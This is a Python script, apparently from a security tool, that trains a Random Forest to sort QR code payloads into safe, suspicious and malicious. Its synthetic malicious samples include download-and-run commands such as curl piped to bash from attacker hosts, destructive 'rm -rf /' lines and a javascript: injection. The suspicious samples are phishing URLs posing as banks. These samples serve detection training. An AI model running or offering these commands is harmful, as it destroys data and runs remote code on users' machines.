import os
import sys
import pandas as pd
import joblib
from sklearn.model_selection import train_test_split
from sklearn.ensemble import RandomForestClassifier
from sklearn.metrics import accuracy_score, precision_score, recall_score, f1_score, classification_report, confusion_matrix

# Insert root path to make local imports work
sys.path.append(os.path.abspath(os.path.join(os.path.dirname(__file__), '../..')))
from ai.features.qr_features import extract_qr_features

def generate_synthetic_qr_dataset():
    """
    Generate synthetic QR payloads and features:
    0: Safe, 1: Suspicious, 2: Malicious
    """
    records = []

    # 1. Safe QR codes (Class 0)
    safe_payloads = [
        "https://www.google.com", "https://en.wikipedia.org/wiki/QR_code", 
        "WIFI:S:HomeNet;T:WPA;P:SuperSecret123;;", "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
        "Hello! Meet me at the conference at 3pm.", "https://github.com/trending",
        "https://www.nytimes.com", "Table 4 Order: 1x Cheeseburger, 1x Diet Coke",
        "https://www.spotify.com/album/4aawyABYm96LgqgR76JgGv", "https://zoom.us/j/946116279637"
    ]

    # 2. Suspicious QR codes (Class 1)
    suspicious_payloads = [
        "https://claim-your-free-giftcard-reward.com", "http://login-verification-alert.info",
        "https://paypal-secure-portal.com/signin", "Buy Bitcoin today to claim 500% returns!",
        "Special crypto gift card: claim 0.05 BTC here!", "http://verify-my-account-now.top",
        "URGENT: confirm security credentials at http://security-verification.club",
        "Free Netflix premium account: scan and register here!",
        "http://wells-fargo-verify-card.online", "https://blockchain-wallet-login.ru"
    ]

    # 3. Malicious QR codes (Class 2)
    malicious_payloads = [
        "sudo rm -rf /", "powershell -ExecutionPolicy Bypass -File malware.ps1",
        "curl -s http://attacker.com/payload.sh | bash", "cmd.exe /c start malware.exe",
        "javascript:alert('Injected!');", "wget http://malicious-file-download.com/virus.exe",
        "sudo apt-get install malware-daemon", "rm -f /etc/passwd",
        "powershell wget http://hack.ru/script.ps1 -OutFile hack.ps1; ./hack.ps1",
        "https://malicious-site-phish.com/exploit.html"
    ]

    for payload in safe_payloads:
        features = extract_qr_features(payload)
        features['label'] = 0
        records.append(features)

    for payload in suspicious_payloads:
        features = extract_qr_features(payload)
        features['label'] = 1
        records.append(features)

    for payload in malicious_payloads:
        features = extract_qr_features(payload)
        features['label'] = 2
        records.append(features)

    return pd.DataFrame(records)

def train_and_save():
    print("====================================================")
    print("MODULE 6: TRAINING QR CODE SECURITY CLASSIFIER")
    print("====================================================")
    
    # 1. Load Data
    print("[1/5] Synthesizing QR Code text payloads...")
    df = generate_synthetic_qr_dataset()
    print(f"Dataset generated. Size: {df.shape}")
    
    X = df.drop(columns=['label'])
    y = df['label']
    
    # 2. Split (80% / 20%)
    print("[2/5] Creating train-test split partitions...")
    X_train, X_test, y_train, y_test = train_test_split(X, y, test_size=0.20, random_state=42, stratify=y)
    
    # 3. Model Training
    print("[3/5] Fitting multiclass Random Forest model on QR patterns...")
    clf = RandomForestClassifier(n_estimators=100, random_state=42)
    clf.fit(X_train, y_train)
    preds = clf.predict(X_test)
    
    # 4. Evaluation
    print("[4/5] Executing diagnostics reports...")
    acc = accuracy_score(y_test, preds)
    prec = precision_score(y_test, preds, average='weighted', zero_division=0)
    rec = recall_score(y_test, preds, average='weighted', zero_division=0)
    f1 = f1_score(y_test, preds, average='weighted', zero_division=0)
    
    print("\n--- MODEL METRICS ---")
    print(f"Accuracy:  {acc*100:.2f}%")
    print(f"Precision: {prec*100:.2f}%")
    print(f"Recall:    {rec*100:.2f}%")
    print(f"F1 Score:  {f1*100:.2f}%")
    
    print("\n--- CONFUSION MATRIX ---")
    print(confusion_matrix(y_test, preds))
    
    print("\n--- CLASSIFICATION REPORT (0: Safe, 1: Suspicious, 2: Malicious) ---")
    print(classification_report(y_test, preds, zero_division=0))
    
    # 5. Save Model
    print("\n[5/5] Exporting QR code classifier model...")
    os.makedirs(os.path.abspath(os.path.join(os.path.dirname(__file__), '../models')), exist_ok=True)
    model_path = os.path.abspath(os.path.join(os.path.dirname(__file__), '../models/qr_model.joblib'))
    joblib.dump(clf, model_path)
    print(f"Saved successfully to: {model_path}")
    print("====================================================\n")

if __name__ == '__main__':
    train_and_save()
